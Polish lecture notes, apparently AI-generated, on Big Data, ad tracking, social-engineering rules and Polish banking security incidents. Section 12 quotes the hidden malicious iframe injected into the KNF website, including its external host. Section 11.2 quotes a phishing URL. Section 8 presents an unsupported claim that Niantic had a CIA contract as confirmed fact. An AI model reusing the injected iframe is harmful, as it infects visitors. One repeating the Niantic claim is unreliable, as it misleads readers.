# Kimi K2 Thinking - Run 1

Token count: 11988
Word count: 4308
Character count: 32894

---

# Notatka z wykładu: Big Data, bezpieczeństwo i socjotechnika w cyfrowej rzeczywistości

## 1. Wprowadzenie do ery Big Data i fundamentalne pojęcia

**Big Data** to termin określający zbiory danych o tak ogromnej wielkości, złożoności i szybkości generowania, że tradycyjne metody przetwarzania stają się niewystarczające. Współcześnie każdy nasz cyfrowy ślad – od kliknięcia w link, przez zakup online, aż po lokalizację wyciągniętego telefonu – staje się częścią gigantycznych baz danych, które firmy wykorzystują do optymalizacji swoich usług, predykcji zachowań i generowania zysków.

**Kluczowe cechy Big Data (często określane jako 3V):**
- **Volume (wielkość)** – ogromna ilość danych generowanych każdej sekundy (terabajty, petabajty)
- **Velocity (szybkość)** – dane pojawiają się i muszą być przetwarzane w czasie rzeczywistym
- **Variety (różnorodność)** – dane strukturalne (bazy SQL), półstrukturalne (JSON, XML) i niestrukturalne (obrazy, wideo, tekst)

W trakcie wykładu prowadzący podkreślił, że wykorzystanie Big Data nie jest już domeną tylko wielkich korporacji technologicznych, ale przeniknęło do każdej sfery życia – od administracji publicznej, przez bankowość, po małe sklepy internetowe. Dane stały się nową walutą, często bardziej wartościową niż tradycyjne pieniądze, bo pozwalają na predykcję przyszłych zachowań i manipulację decyzjami konsumentów.

## 2. Optymalizacja serwisów i sprzężenie zwrotne w marketingu

Jednym z podstawowych zastosowań Big Data jest **optymalizacja serwisów internetowych** pod kątem responsywności i szybkości działania. Analizując dane z sesji użytkowników (np. jak długo czekają na załadowanie strony, które elementy klikają pierwsze, gdzie się zatrzymują), firmy mogą identyfikować wąskie gardła i poprawiać wydajność. To jednak tylko wierzchołek góry lodowej.

Znacznie bardziej zaawansowanym – i kontrowersyjnym – zastosowaniem jest **sprzężenie zwrotne z mediów społecznościowych i wyszukiwarek** służące optymalizacji produktów, które jeszcze nie istnieją. Prowadzący opisał mechanizm, który można nazwać **"testowaniem rynku przez iluzję"**:

1. Firma tworzy koncepcję produktu (np. nowy smartfon, zabawkę, usługę)
2. Przygotowuje profesjonalną kampanię reklamową, tak jakby produkt już istniał
3. Uruchamia reklamy w różnych kanałach (Google Ads, Facebook, Instagram)
4. Analizuje reakcję użytkowników: kliknięcia, komentarze, udostępnienia, wyszukiwania
5. Na podstawie feedbacku decyduje o:
   - Skali produkcji (ile sztuk wyprodukować)
   - Cenie (jaką cenę ustalić w danym regionie geograficznym)
   - Czasie wprowadzenia na rynek
   - Funkcjach, które należy dodać lub usunąć

**Wstaw obrazek: `0 (3).pdf` (strona 159-160) – struktury społeczności Twittera**

Na slajdach 159-160 widzimy wizualizacje struktur społecznościowych na Twitterze, które doskonale ilustrują, jak dane o interakcjach między użytkownikami mogą być analizowane. Są dwa główne typy struktur:
- **Support Network** (sieć wsparcia) – gdzie centralne konto (np. @DellCares) jest hubem, a użytkownicy (spokes) interagują z hubem, ale też między sobą, tworząc gęste, wewnętrzne grupy
- **Broadcast Network** (sieć rozgłoszenia) – gdzie centralne konto (np. influencer) jest hubem, a użytkownicy tylko odbierają treści, nie łącząc się ze sobą

Te struktury pokazują, jak analiza połączeń społecznych (Social Network Analysis) pozwala identyfikować wpływowych użytkowników, przewidywać trendy i personalizować przekazy marketingowe.

## 3. Wyszukiwanie obrazów i inżynieria odwrotna

Współczesne systemy Big Data potrafią nie tylko analizować tekst, ale również **obrazy i multimedia**. Narzędzia takie jak **Yandex Obrazy** czy **Google Lens** wykorzystują zaawansowane algorytmy sztucznej inteligencji (CNN – Convolutional Neural Networks) do analizy treści wizualnych. Mechanizm działania jest następujący:

1. Użytkownik wysyła zdjęcie lub link do obrazu
2. System wykonuje **analizę cech** (feature extraction) – rozpoznaje obiekty, twarze, teksty, kolory, kształty
3. Porównuje wyciągnięte cechy z indeksem miliardów zaindeksowanych obrazów z internetu
4. Zwraca wyniki podobnych lub identycznych obrazów wraz z metadanymi (gdzie się pojawiły, kiedy, w jakim kontekście)

To ma ogromne implikacje zarówno pozytywne (np. weryfikacja fałszywych wiadomości, znajdowanie źródeł informacji) jak i negatywne (możliwość dochodzenia do źródeł zdjęć, profilowanie użytkowników, inwigilacja). Prowadzący podkreślił, że te technologie były już dostępne w 2018-2019 roku, a obecnie są jeszcze bardziej zaawansowane.

**Wstaw obrazek: `0 (3).pdf` (strona 161) – wyszukiwanie zdjęć wg cech**

## 4. Systemy podatkowe jako narzędzie kontroli: od JPK do KSeF

Jednym z najbardziej spektakularnych przykładów wykorzystania Big Data przez państwo jest **transformacja systemu podatkowego w Polsce**. Proces ten ilustruje, jak dane gromadzone "na wczoraj" mogą stać się narzędziami kontroli "na jutro".

### Jednolity Plik Kontrolny (JPK)

Wprowadzony około 2016 roku, JPK był rewolucją w stosunkach podatnik–fiskus. Obowiązek ten dotyczył:
- Mikroprzedsiębiorców
- Małych, średnich i dużych przedsiębiorstw

**Struktura JPK obejmowała:**
- **JPK_KR** – dane z ksiąg rachunkowych
- **JPK_WB** – dane z wyciągów bankowych
- **JPK_MAG** – dane z magazynów
- **JPK_VAT** – dane z ewidencji VAT
- **JPK_FA** – dane o fakturach VAT
- **JPK_PKPIR** – dane z podatkowej księgi przychodów i rozchodów
- **JPK_EWP** – dane z ewidencji przychodów
- **JPK_SF** – sprawozdania finansowe elektroniczne
- **JPK_VDEK** – od 1 stycznia 2020, zastępujący JPK VAT i deklaracje VAT

**Mankament JPK:** Dane były wysyłane **raz na miesiąc**, co uniemożliwiało **weryfikację w czasie rzeczywistym**. Fiskus otrzymywał historię, a nie bieżącą sytuację.

**Wstaw obrazek: `0 (3).pdf` (strona 162) – Jednolity Plik Kontrolny**

### Krajowy System e-Faktur (KSeF)

"Jutro" o którym mówił prowadzący, to **KSeF**, uruchomiony w 2022 roku (z przełożeniami i problemami technicznymi). KSeF to system, gdzie:
- Faktura jest wysyłana **w czasie rzeczywistym** do Ministerstwa Finansów
- W momencie kliknięcia "wyślij fakturę" dane trafiają natychmiast do systemu
- Ministerstwo ma pełny wgląd w **przepływy towarowe** i powiązania między firmami
- System ma **uszczelnić** podatki i wyeliminować wyłudzenia VAT

**Implikacje:** To nie tylko narzędzie kontroli podatkowej, ale potencjalnie **narzędzie profilowania gospodarczego** całych łańcuchów dostaw.

**Wstaw obrazek: `0 (3).pdf` (strona 163) – przykład korekty zeznania rocznego**

## 5. Przykład dynamicznego pricingu i wartość danych osobowych

Prowadzący przedstawił prowokacyjny scenariusz, który 6 lat temu (ok. 2018) brzmiał jak science fiction, ale dziś nabiera realnych kształtów:

**Scenariusz: Różne ceny czekolady dla różnych klientów**
- Klient A: płaci 6 zł za czekoladę
- Klient B: płaci 10 zł za tę samą czekoladę
- Różnica: 4 zł

**Jak to możliwe?** Przez **profilowanie i wartość danych**. Jeśli klient A jest "uprzywilejowany" – np. ma wyższy dochód, lojalność wobec marki, dostęp do ekskluzywnych promocji – może otrzymać niższą cenę. Ale istnieje drugie dno...

**Haczyk podatkowy:** Prowadzący zasugerował, że Ministerstwo Finansów może w przyszłości potraktować tę różnicę (4 zł) jako **dodatkowy przychód** dla klienta A. Dlaczego? Bo klient A "sprzedał" swoje dane osobowe (profil, preferencje, historię zakupów) w zamian za rabat. W świetle prawa podatkowego, jeśli otrzymujesz korzyść majątkową (rabat) w zamian za coś (dane), to może to być traktowane jako **przychód podlegający opodatkowaniu**.

W 2024 roku, gdy system KSeF jest już wdrożony, a dane transakcyjne są na bieżąco monitorowane, taka interpretacja staje się realnym zagrożeniem. Prowadzący podkreślił: "Pamiętajcie państwo, gdyby przypadkiem się ziściło, to ja proponowałem to pierwszy, 6 lat temu."

**Wstaw obrazek: `0 (3).pdf` (strona 163) – schemat "jutro może zaskoczyć"**

## 6. E-paragony: od koncepcji do rzeczywistości

**E-paragon** to elektroniczna wersja paragonu fiskalnego, która zastępuje papierowy odpowiednik. Ministerstwo Finansów wprowadziło możliwość wydawania e-paragonów, co ma kilka twarzy:

**Oficjalne korzyści:**
- Wygoda dla sprzedawcy i klienta (brak konieczności drukowania)
- Ochrona środowiska (mniej papieru)
- Bezpieczeństwo w pandemii (mniej kontaktu fizycznego)
- Możliwość wyboru przez klienta (papierowy vs elektroniczny)

**Drugie dno – wartość danych:** Dane z paragonów są **bezcenne** dla:
- **Banków** – wiedzą, gdzie i za co klient płaci
- **Marketów i firm** – budują dokładne profile konsumenckie
- **Ministerstwa Finansów** – mogą sprzedać hurtowo dane Big Techom (Google, Meta, Amazon)
- **Big Tech** – uzyskują mikro-dane o zachowaniach zakupowych

Prowadzący podejrzewa, że "tutaj dosyć duże pieniądze są w grze" i toczy się walka o to, jak szczegółowe dane mogą być sprzedawane. **W 99% klienci nie będą tego świadomi.**

**Wstaw obrazek: `0 (3).pdf` (strona 164) – e-paragon jako usługa e-administracji**

## 7. Mechanizmy trackingu online: od ciasteczek do aukcji neuronowych

### 7.1. Ciasteczka (Cookies) i ich ewolucja

**Cookies** to małe pliki tekstowe zapisywane na urządzeniu użytkownika przez przeglądarkę, które służą do:
- Zapamiętywania sesji logowania
- Śledzenia zachowań użytkownika na stronie
- Personalizacji reklam
- Budowania profili użytkowników

**RFC 2965 (później RFC 6265)** to standard IETF opisujący mechanizm HTTP State Management. Definiuje:
- Nagłówki `Set-Cookie` i `Cookie`
- Atrybuty: `Expires`, `Max-Age`, `Domain`, `Path`, `Secure`, `HttpOnly`
- Mechanizmy bezpieczeństwa i prywatności

**Wstaw obrazek: `0 (3).pdf` (strona 171-172) – RFC 6265 HTTP State Management Mechanism**

**Cookies w DNS:** Prowadzący wspomniał o **DNS Cookies** (RFC 7873), które to jednak mają na celu ochronę przed atakami DDoS i zatruciem cache DNS, a nie śledzenie użytkowników. To ważne rozróżnienie – cookies w HTTP służą do śledzenia, cookies w DNS do bezpieczeństwa.

**Wstaw obrazek: `0 (3).pdf` (strona 173-174) – DNS Cookies**

### 7.2. Aukcje reklamowe w czasie rzeczywistym (RTB)

Jednym z najbardziej fascynujących (i niepokojących) mechanizmów jest **Real-Time Bidding (RTB)** – aukcja reklamowa trwająca **200 milisekund**, podczas której **każdy użytkownik jest sprzedawany** reklamodawcom.

**Uczestnicy ekosystemu:**
- **Reklamodawca** – firma chcąca wyświetlić reklamę
- **Agencja mediowa** – pośrednik planujący kampanie
- **DSP (Demand-Side Platform)** – platforma popytu, gdzie reklamodawcy kupują reklamy
- **SSP (Supply-Side Platform)** – platforma podaży, gdzie wydawcy sprzedają przestrzeń reklamową
- **DMP (Data Management Platform)** – broker danych, gromadzący i profilujący użytkowników
- **Ad Exchange** – giełda reklam, gdzie odbywa się aukcja

**Proces aukcji (w 200ms):**
1. Użytkownik wchodzi na stronę
2. Strona wysyła zapytanie do SSP
3. SSP przekazuje dane o użytkowniku do Ad Exchange
4. DMP dostarcza profil użytkownika (ID, płeć, wiek, lokalizacja, zainteresowania, historia)
5. DSP odbiera informacje i reklamodawcy licytują cenę wyświetlenia reklamy
6. Najwyższa oferta wygrywa i reklama jest natychmiast wyświetlana

**Wstaw obrazek: `0 (3).pdf` (strona 166-168) – schemat aukcji RTB, DSP, SSP, DMP**

**Dane przekazywane w zapytaniu aukcyjnym:**
- Identyfikator użytkownika
- Płeć
- Rok urodzenia
- Numer IP
- Lokalizacja geograficzna
- Zainteresowania
- Link/strona, z której przyszedł użytkownik
- Treść wyszukiwania, która doprowadziła na stronę
- Kategoria strony

**Cena:** Średnio **0,005 USD** za wyświetlenie. To niewielka kwota, ale przy milionach użytkowników i miliardach wyświetleń staje się ogromnym biznesem.

**Synchronizacja ciasteczek (Cookie Syncing):** Po zakończeniu aukcji identyfikator użytkownika trafia do zwycięzcy. Dzięki temu platforma DSP może rozpoznać tego samego użytkownika w kolejnych aukcjach i budować jego profil. To proces ciągły i automatyczny.

**Wstaw obrazek: `0 (3).pdf` (strona 170) – schemat synchronizacji ciasteczek**

### 7.3. Piksele śledzące (Web Beacons/Tracking Pixels)

Najbardziej podstępną formą trackingu są **piksele śledzące** – miniaturowe obrazki (często 1x1 piksel, przezroczyste GIF-y) osadzone w treści strony, które są niewidoczne dla użytkownika, ale pozwalają na:
- Potwierdzenie otwarcia wiadomości e-mail
- Śledzenie odwiedzin konkretnych sekcji strony
- Zbieranie adresów IP i metadanych
- Budowanie szczegółowych map zachowań użytkowników

**Przykład techniczny:** Prowadzący przeanalizował piksel z serwisu Niebezpiecznik.pl:
- Format: GIF 89a
- Rozmiar: 1x1 piksel
- Wielkość pliku: 44 bajty
- Zawartość: 44 × 8 = 352 bity informacji identyfikacyjnej
- Działanie: Gdy przeglądarka ładuje stronę, automatycznie pobiera ten obrazek z serwera trackerowego (np. `stats.g.doubleclick.net`), ujawniając:
  - Adres IP użytkownika
  - User-Agent (przeglądarka, system operacyjny)
  - Referrer (skąd przyszedł)
  - Cookies (jeśli są ustawione)

**Wstaw obrazek: `0 (3).pdf` (strona 178) – zrzut Wiresharka z pikselem GIF**

**Skuteczność:** Nawet jeśli użytkownik nie kliknie niczego, samo załadowanie strony z pikselem śledzącym jest **potwierdzeniem obecności** i dostarcza danych do profilowania.

## 8. Wykorzystanie danych w wywiadzie gospodarczym i kontrwywiadzie

Prowadzący podkreślił, że dane gromadzone przez trackery nie służą tylko reklamie. Mogą być wykorzystane do **wywiadu gospodarczego** w sposób, który kiedyś wymagał wysłania agenta terenowego, a dziś wymaga tylko **dostępu do hurtowych baz danych**.

**Scenariusz:** Firma X chce poznać plany rozwojowe firmy Y:
1. Kupuje dane o użytkownikach z firmy Y (z trackera, DMP)
2. Analizuje, które zespoły w firmie Y szukają informacji o określonych technologiach (np. szukają w google: "implementacja AI w logistyce")
3. Zestawia to z LinkedIn profilami pracowników (którzy sami ujawniają swoje projekty)
4. Odtwarza mapę projektów, budżetów i strategicznych kierunków rozwoju

**Koszt:** Zamiast agenta za dziesiątki tysięcy złotych miesięcznie, wystarczy **subskrypcja danych** za kilkaset dolarów.

**Przykład Pokemon Go:** Prowadzący użył tej gry jako przykładu **genialnego narzędzia rekrutacyjnego** służb:
- Gracze (często młodzi, naiwni) dostają punkty za zbieranie Pokemonów w różnych lokalizacjach
- Aby zdobyć rzadkie Pokemony, muszą fotografować miejsca, do których nie zagląda Google Street View
- **Efekt:** Tanio i skutecznie zwerbowano tysiące "agentów" do fotografowania miejsc publicznych i prywatnych
- Wydawca (Niantic) miał umowę z CIA – fakt potwierdzony później przez media

**Wstaw obrazek: `0 (3).pdf` (strona 202-203) – typy pracowników i ich podatności socjotechniczne**

## 9. Trackery na serwisach publicznych i medycznych – raport COOKIEBOT

Jednym z najbardziej szokujących odkryć był **raport COOKIEBOT** z 2019 roku, który przeanalizował trackery na **serwisach rządowych i medycznych** w Europie.

**Kontekst:** Serwisy publiczne (.gov, .health) są finansowane z pieniędzy podatników, więc powinny być neutralne i nieśledzące. Tymczasem raport wykazał obecność setek trackerów komercyjnych.

**Kraje objęte raportem:** Francja, Włochy, Wielka Brytania, Niemcy, Hiszpania. **Polska nie była w raporcie**, ale prowadzący podkreślił, że sytuacja jest podobna lub gorsza.

**Typy wrażliwych serwisów z trackerkami:**
- **Poradnie HIV/AIDS** – pytania: "Czy mam HIV?", "Jakie są symptomy?"
- **Poradnie ciążowe** – pytania o aborcję, prawa ciężarnych
- **Poradnie zdrowia psychicznego** – depresja, myśli samobójcze
- **Poradnie alkoholowe** – uzależnienie, terapie
- **Poradnie onkologiczne** – nowotwory

**Trackery:** Google Analytics, Facebook Pixel, DoubleClick, AddThis i setki innych. Dzięki nim:
- Użytkownik szukający informacji o HIV na francuskim serwisie gov.fr dostaje natychmiast reklamy leków antyretrowirusowych w Google i Facebooku
- Zainteresowanie tematem aborcji na włoskim serwisie gov.it skutkuje reklamami klinik w mediach społecznościowych
- Osoba w depresji po wizycie na brytyjskim NHS.uk widzi reklamy terapii i leków antydepresyjnych

**Implikacje:** To jest **zniesienie tajemnicy lekarskiej i intymności** na skalę masową. Użytkownik nie wyrażał świadomej zgody, a jego najbardziej wrażliwe dane są sprzedawane na giełdzie reklamowej.

**Wstaw obrazek: `0 (3).pdf` (strona 181) – COOKIEBOT, trackery na serwisach medycznych i rządowych**

## 10. Socjotechnika – 6 reguł manipulacji psychologicznej

Socjotechnika to **sztuka wykorzystywania psychologii ludzkiej** do manipulowaniem ludźmi, aby wykonali określone działania (np. podali hasła, przesłali pieniądze, zainstalowali malware). Prowadzący przedstawił **6 fundamentalnych reguł** (opartych na badaniach Roberta Cialdiniego), które są wykorzystywane w atakach:

### 1. Reguła Wzajemności (Reciprocity)
- **Mechanizm:** Jeśli ktoś daje nam coś (prezent, przysługę, informację), czujemy natychmiastową, nieodpartą potrzebę odwdzięczenia się.
- **Zastosowanie w atakach:** Haker wysyła "darmową poradę" lub "prezent" (np. fałszywy kupon rabatowy), a potem prosi o "małą przysługę" (np. podanie hasła do sprawdzenia konta).
- **Obrona:** Pamiętaj – w cyberprzestrzeni NIC NIE JEST ZA DARMO. Każdy "prezent" ma cenę.

### 2. Reguła Konsekwencji (Consistency)
- **Mechanizm:** Jeśli publicznie zobowiążemy się do czegoś, będziemy dążyć do realizacji tego celu, nawet gdy okoliczności się zmienią.
- **Zastosowanie w atakach:** Atakujący prosi o małe zobowiązanie ("Czy potwierdzisz swój adres e-mail?"), potem coraz większe ("A teraz podaj hasło do weryfikacji").
- **Obrona:** Każde zobowiązanie wymaga kilku sekund refleksji – **zawsze przerywaj sekwencję**.

### 3. Reguła Dowodu Społecznego (Social Proof)
- **Mechanizm:** Łatwiej nam podjąć decyzję, jeśli widzimy, że "inni też tak robią".
- **Zastosowanie w atakach:** Fałszywe opinie, fałszywe statystyki ("98% użytkowników potwierdziło swoje dane"), fałszywe recenzje.
- **Obrona:** Sprawdzaj niezależne źródła, nie ufaj tylko temu, co widzisz na jednej stronie.

### 4. Reguła Sympatii (Liking)
- **Mechanizm:** Chętniej ulegamy prośbom osób, które lubimy.
- **Zastosowanie w atakach:** Atakujący buduje "sympatię" – używa przyjaznego tonu, znajduje wspólne zainteresowania (via social media), podszywa się pod znaną osobę.
- **Obrona:** **Sympatia nie jest kryterium zaufania** w cyberprzestrzeni.

### 5. Reguła Autorytetu (Authority)
- **Mechanizm:** Trudno przeciwstawić się osobie, która wydaje się mieć władzę, wiedzę lub doświadczenie.
- **Zastosowanie w atakach:** Podszywanie się pod policjanta, urzędnika, szefa, IT, bank, służby zdrowia.
- **Obrona:** **Zadawaj pytania** – nawet autorytet musi odpowiadać na konkretne pytania. Prawdziwy urzędnik nie poprosi o hasło.

### 6. Reguła Niedostępności (Scarcity)
- **Mechanizm:** Im coś jest trudniej dostępne, tym wyżej je cenimy.
- **Zastosowanie w atakach:** "Oferta ważna tylko 5 minut!", "Ostatnie wolne miejsce!", "Natychmiast zablokujemy twoje konto, jeśli nie potwierdzisz danych w ciągu 7 minut!".
- **Obrona:** Prawdziwe ostrzeżenia od banków czy urzędów **nikdy nie mają nagłych terminów**. Zawsze możesz zadzwonić i zweryfikować.

**Wstaw obrazek: `0 (3).pdf` (strona 188) – 6 reguł socjotechniki**

**Dodatkowe aspekty:** Prowadzący podkreślił, że socjotechnika może być **celowa** (planowany atak) lub **niecelowa** (osoby podświadomie manipulujące innymi). Współcześnie algorytmy potrafią **analizować komunikację niewerbalną** – gesty, mimikę, ton głosu – przez kamerki w laptopach i telefonach, co umożliwia jeszcze głębsze profilowanie ofiar.

**Wstaw obrazek: `0 (3).pdf` (strona 193) – komunikacja werbalna vs niewerbalna**

## 11. Ataki na sektor finansowy – studium przypadków

### 11.1. Kancelaria Lex Superior i BitTorrent

W 2015 roku kancelaria Lex Superior wysyłała **przedsądowe wezwania do zapłaty** do osób, które rzekomo udostępniały pliki przez BitTorrent.

**Mechanizm działania kancelarii:**
1. **Lex Superior** (spółka z o.o.) nabyła "licencję" na ściganie piractwa dla konkretnych filmów
2. Umieściła plik w sieci BitTorrent i sama go "seedingowała" (udostępniała)
3. Zbierana lista peerów (osób pobierających/udostępniających)
4. Zgłoszenie na policję (Komenda Miejska w Olsztynie, sygn. I Ds. 1180/14)
5. Policja w ramach dochodzenia **in rem** (przeciwko rzeczy) ustalała, kto był abonentem danego IP
6. Kancelaria otrzymywała dane abonenta od policji i wysyłała wezwanie
7. **Wezwanie:** Zapłać 750 zł lub wyjaśnij okoliczności (groziło ściganiem karnym za art. 116 ustawy o prawie autorskim – do 2 lat więzienia)

**Problem prawny i etyczny:** Kancelaria **sama tworzyła przestępstwo**, udostępniając plik, a potem ścigała za jego pobieranie. Policja była niejako "narzędziem" do zbierania danych. To przykład **podatności proceduralnej** – wykorzystania systemu prawnego do nieetycznego działania.

**Wstaw obrazek: `0 (3).pdf` (strona 185-186) – pismo Lex Superior**

### 11.2. Atak phishingowy na BZ WBK (2016)

W maju 2016 roku hakerzy podszyli się pod **BZ WBK** (obecnie Santander). Rozesłali maile z fałszywą informacją o **zablokowaniu konta**.

**Cechy ataku:**
- **Nagłówek:** "Blokada rachunku BZ WBK"
- **Treść:** Informacja o nieautoryzowanym dostępie, prośba o weryfikację na fałszywej stronie
- **Link:** `http://centrum24.pw/?email=emailaofiary.pl` (domena `.pw` – zamiast oficjalnej `bzwbk.pl`)
- **Strona:** Perfekcyjnie skopiowana strona logowania

**Co było innowacyjne:** Atak był **targetowany** – hakerzy mieli prawdziwe adresy e-mail klientów BZ WBK.

**Skąd mieli adresy?** Prawdopodobnie wcześniejszy wyciek lub zakup z dark webu. W 2016 roku BZ WBK miał już **autoryzację dwuskładnikową** (SMS/token), więc samo hasło nie wystarczyło. Ale atak był **przygotowaniem do przyszłego ataku** – zbierano dane logowań, żeby wykorzystać je, gdyby ktoś nie miał włączonej 2FA.

**Wstaw obrazek: `0 (3).pdf` (strona 198) – fałszywy e-mail BZ WBK**

### 11.3. Konfiguracja BZ WBK i płatności bez SMS (2015-2016)

We wrześniu 2015 roku BZ WBK wprowadził zmianę: **płatności Przelewem24 poniżej 10 000 zł nie wymagają autoryzacji SMS/tokenem**.

**Problem techniczny:** W marcu 2016 klienci zaczęli skarżyć, że w ich ustawieniach konta **zmieniło się na "nie wymaga autoryzacji"**, mimo że byli pewni, że mieli "wymaga".

**Przyczyna:** Błąd informatyka. Pola w bazie danych były źle policzone i **brakowało jednego pola**. Informatyk, zamiast ustawić domyślnie "bezpiecznie" (wymaga autoryzacji), ustawił wszystkim "niebezpiecznie" (nie wymaga).

**Wina:** **Czynnik ludzki + brak procedur bezpieczeństwa**. Informatyk nie miał przeszkolenia w zakresie bezpieczeństwa. W bezpiecznym podejściu **domyślnie ustawia się MAKSIMUM zabezpieczeń**, a użytkownik sam je poluzuje. Tutaj było odwrotnie.

**Wstaw obrazek: `0 (3).pdf` (strona 198-199) – odpowiedź BZ WBK**

### 11.4. Tracker w mBanku (Gemius)

W maju 2016 roku w serwisie mBanku (część zalogowana) został znaleziony **tracker Gemius** (`ghmpl.hit.gemius.pl`). Tracker był osadzony w sekcji "Historia operacji".

**Problem:** **Żaden zewnętrzny skrypt nie powinien znajdować się w części zalogowanej banku**. To narusza podstawowe zasady bezpieczeństwa.

**Wyjaśnienie mBanku:**
- Dane były wysyłane **anonimowo** (bez możliwości powiązania z rzeczywistym klientem)
- Gemius nie przekazywał danych innym podmiotom
- Dane służyły do **mierzenia ruchu na stronie**

**Ryzyko:** Jeśli inna domena (np. sklep) używa Gemiusa, może **synchronizować cookies** i powiązać:
- Dane bankowe (saldo, operacje) z profilem zakupowym
- Informacje o stanie finansowym klienta z jego zainteresowaniami

**Wstaw obrazek: `0 (3).pdf` (strona 206) – zrzut HTTP request do Gemiusa**

### 11.5. Wyciek e-maili w Idea Banku

W kwietniu 2018 roku Idea Bank wysłał newsletter do klientów, ale w polu **"Do"** wpisał **wszystkie adresy e-mail widoczne** (nie użył BCC). Efekt: każdy klient widział e-maile wszystkich innych klientów.

**Kto zawinił?** Możliwe scenariusze:
- **Nowy pracownik, nieprzeszkolony** – nie wiedział, jak używać BCC
- **Przeszkolony, ale nieuważny** – wiedział, ale zignorował procedury
- **Stary pracownik, nowe obowiązki** – wcześniej wysyłał maile wewnętrzne, gdzie CC było normą

**Wina systemowa:** **Informatycy Idea Banku** powinni skonfigurować serwer pocztowy tak, aby **uniemożliwić wysłanie** wiadomości z więcej niż np. 5 adresami w polu "Do" lub automatycznie przenosić wszystkie adresy do BCC.

**Wstaw obrazek: `0 (3).pdf` (strona 200) – fałszywy e-mail Idea Banku**

## 12. Atak na KNF i wykorzystanie podatności proceduralnej

W 2013 roku serwis **KNF.gov.pl (Komisja Nadzoru Finansowego)** został zainfekowany. KNF udostępniała bankom wytyczne nadzorcze, raporty i akty prawne.

**Atak:**
- Hakerzy wstrzykneli złośliwy kod JavaScript do pliku `accordian-src.js`
- Kod: `<iframe src="https://sap.misapor.ch/vishop/view.jsp?pagenum=1" width="0" height="0">` (niewidoczny)
- Pracownicy banków ściągali plik z KNF i **przechodzili przez serwery w Chinach**
- Złośliwe oprogramowanie (MD5: C136488F63B3617B25B58209E452908C) infekowało sieci bankowe

**Wniosek:** Nawet **serwisy nadzorcze** nie są odporne. Podatność nie musi być techniczna – może być proceduralna (brak weryfikacji plików przed publikacją).

**Wstaw obrazek: `0 (3).pdf` (strona 208) – zainfekowany kod KNF**

## 13. Czynnik ludzki jako główna podatność – typologia pracowników

Prowadzący przedstawił **typologię pracowników** pod kątem bezpieczeństwa:

### 13.1. Potencjalni zdrajcy/kolaboranci
- **Aktualizator** – kolekcjonuje wszystkie wersje oprogramowania, nawet pirackie
- **Autorytet** – próbuje być "hakerem etycznym", ale bez zgody firmy
- **Guerrilla** – świadomie łamie przepisy, bo "i tak wszystko jest do niczego"
- **Kompresor** – kopiuje wszystko, co może, na dyski zewnętrzne
- **Maniak** – "kopiuje wszystko, co wpadnie w jego ręce, bez względu na jakość"
- **No-life** – kolekcjoner pirackiego oprogramowania
- **Operator Szalonej Matrycy** – masowo powiela pliki z internetu
- **Pedant** – precyzyjnie kataloguje piraty, z nalepkami imitującymi oryginały
- **Wesołek** – zbiera filmy komediowe, zdjęcia, memy (ryzyko przekazywania danych przez "zabawne" treści)

### 13.2. Pracownicy niewtajemniczeni
- **Nowy pracownik** – nie wie, jak postępować z danymi
- **Nieprzeszkolony** – słyszał o procedurach, ale nie rozumie ich
- **Niefrasobliwy** – wie, ale olewa procedury
- **Nieświadomy** – nie rozumie wartości danych, które ma dostęp

**Wstaw obrazek: `0 (3).pdf` (strona 197) – typologia pracowników**

**Wnioski:**
- **Czynnik ludzki jest nieprzewidywalny**
- **Nie można usunąć człowieka z procesu**, ale można go **automatyzować i monitorować**
- **Rekrutacja HR często ignoruje aspekty bezpieczeństwa** – certyfikaty != odpowiedzialność

## 14. Bezpieczeństwo systemów – normy i modele

### 14.1. Norma PN-ISO/IEC 27001

**Norma PN-ISO/IEC 27001** to międzynarodowy standard zarządzania bezpieczeństwem informacji. Prowadzący pokazał schemat relacji:

**Zależności:**
- **Wartość informacji** → wymaga **zabezpieczeń**
- **Podatność** + **Zagrożenie** = **Ryzyko**
- **Działanie** → zabezpiecza → zmniejsza ryzyko
- **Wymagania** → wymuszają → działania

**Model:** Aktywem jest **INFORMACJA/DANA**, nie sprzęt czy oprogramowanie. Wartość informacji określa, czy warto wykorzystać podatność.

**Wstaw obrazek: `0 (3).pdf` (strona 212) – schemat zarządzania ryzykiem wg PN-13335**

### 14.2. Warstwy modelu ISO/OSI a bezpieczeństwo

Model ISO/OSI ma 7 warstew. Typowo zabezpieczenia implementuje się tylko na **warstwie 7 (aplikacji)**. Prowadzący podkreślał, że **bezpieczeństwo warstwowe** (defense in depth) jest kluczowe:

- **Warstwa 1 (Fizyczna)** – zabezpieczenia fizyczne, światłowody
- **Warstwa 2 (Łącza danych)** – MAC filtering, VLAN
- **Warstwa 3 (Sieciowa)** – firewalle, IPSec
- **Warstwa 4 (Transportowa)** – TLS/SSL
- **Warstwa 5 (Sesji)** – kontrola sesji, timeouty
- **Warstwa 6 (Prezentacji)** – szyfrowanie danych
- **Warstwa 7 (Aplikacji)** – logowanie, autoryzacja, input validation

**Błąd:** Zabezpieczenie TYLKO jednej warstwy jest niewystarczające. Jedna podatność w warstwie aplikacji może zniszczyć cały system.

**Wstaw obrazek: `0 (3).pdf` (strona 214) – usługi bezpieczeństwa w modelu OSI**

### 14.3. Usługi bezpieczeństwa według norm

Norma definiuje **14 podstawowych usług bezpieczeństwa:**
1. Uwierzytelnianie tożsamości hosta
2. Uwierzytelnianie pochodzenia danych
3. Usługi kontroli dostępu
4. Poufność trybu połączeniowego
5. Poufność trybu bezpołączeniowego
6. Poufność określonego obszaru systemu
7. Poufność przepływu danych
8. Integralność trybu połączeniowego z odzyskiwaniem
9. Integralność trybu połączeniowego bez odzyskiwania
10. Integralność trybu bezpołączeniowego
11. Integralność określonego obszaru systemu (połączeniowa)
12. Integralność określonego obszaru systemu (bezpołączeniowa)
13. Niezaprzeczalność pochodzenia
14. Niezaprzeczalność doręczenia

**Wstaw obrazek: `0 (3).pdf` (strona 213) – usługi bezpieczeństwa**

## 15. HackNation i współczesne trendy w bezpieczeństwie

Prowadzący wspomniał o **HackNation** – polskim hackathonie z udziałem ponad 1200 osób, 300 zespołów.

**Ciekawostki:**
- **170 Access Pointów** w jednej lokalizacji (pod blaszakiem)
- **Polski model językowy** dostępny do wykorzystania w projektach
- **Challenge:** Zablokowano wszystkie AP przez nadmiar prób logowania (nieświadomy atak na infrastrukturę)

**Trend:** Współczesne wydarzenia security coraz częściej integrują **AI/ML**, **sztuczną inteligencję** i **modele językowe**.

## 16. Zakończenie – scenariusz kradzieży smartfona

Na zakończenie wykładu prowadzący zadał pytanie: **Co robisz, gdy ktoś ukradnie twój smartfon z pełną tożsamością cyfrową?**

